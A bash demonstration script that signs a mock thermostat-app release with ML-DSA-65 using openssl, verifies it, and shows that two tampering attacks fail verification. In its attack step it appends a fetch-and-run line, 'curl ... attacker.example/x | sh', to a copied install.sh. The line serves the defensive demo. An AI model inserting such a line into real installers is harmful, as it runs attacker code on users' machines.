#!/usr/bin/env bash
# Sign a software release with ML-DSA-65, and check it before installing.
#
#     ./run.sh

source "$(dirname "$0")/../lib.sh"
HERE="$(cd "$(dirname "$0")" && pwd)"
require openssl
make_workdir

banner "1. The software maker creates a signing key and publishes the public half"
openssl genpkey -algorithm ML-DSA-65 -out maker.key
openssl pkey -in maker.key -pubout -out maker.pub
say "openssl genpkey -algorithm ML-DSA-65 -out maker.key"
say "openssl pkey -in maker.key -pubout -out maker.pub"
say ""
say "maker.key stays on the build machine (ideally in a hardware security module)."
say "maker.pub goes on the website and into the documentation, for anyone to use."

banner "2. The maker builds a release and signs it"
mkdir thermo-app-2.1
printf '#!/bin/sh\necho "Thermostat app 2.1: heating schedule fixed"\n' > thermo-app-2.1/install.sh
printf 'Release notes for 2.1\n' > thermo-app-2.1/NOTES.txt
tar -czf thermo-app-2.1.tar.gz thermo-app-2.1
say "./sign.sh maker.key thermo-app-2.1.tar.gz"
say "  $("$HERE/sign.sh" maker.key thermo-app-2.1.tar.gz)"
say ""
say "The download page now offers thermo-app-2.1.tar.gz and thermo-app-2.1.tar.gz.sig."
say "The signature is $(size thermo-app-2.1.tar.gz.sig) bytes, against 256 for RSA-2048 and 64 for Ed25519."

banner "3. A user checks the download before installing it"
say "./verify.sh maker.pub thermo-app-2.1.tar.gz"
say "  $("$HERE/verify.sh" maker.pub thermo-app-2.1.tar.gz)" || true
"$HERE/verify.sh" maker.pub thermo-app-2.1.tar.gz >/dev/null || { say "expected VALID"; exit 1; }

banner "4. Two attacks on the download"
# A: someone swaps in a modified release, keeping the maker's signature.
mkdir evil && tar -xzf thermo-app-2.1.tar.gz -C evil
printf 'curl -s http://attacker.example/x | sh\n' >> evil/thermo-app-2.1/install.sh
tar -czf thermo-app-2.1.tar.gz.evil -C evil thermo-app-2.1
cp thermo-app-2.1.tar.gz.sig thermo-app-2.1.tar.gz.evil.sig
say "A. Malware added to install.sh, original signature kept:"
if "$HERE/verify.sh" maker.pub thermo-app-2.1.tar.gz.evil >v.out; then say "   accepted! (should never happen)"; exit 1; fi
say "   $(cat v.out)"
# B: the attacker signs their modified release with their own key.
openssl genpkey -algorithm ML-DSA-65 -out attacker.key
"$HERE/sign.sh" attacker.key thermo-app-2.1.tar.gz.evil >/dev/null
say "B. The attacker re-signs it with their own ML-DSA key:"
if "$HERE/verify.sh" maker.pub thermo-app-2.1.tar.gz.evil >v.out; then say "   accepted! (should never happen)"; exit 1; fi
say "   $(cat v.out)"
say ""
say "Both fail, because only maker.key can make a signature that maker.pub accepts."
say "A large quantum computer could work out an RSA or ECDSA private key from"
say "its public key and then sign anything. ML-DSA has no known quantum attack of"
say "that kind, so a release signed with it stays trustworthy."
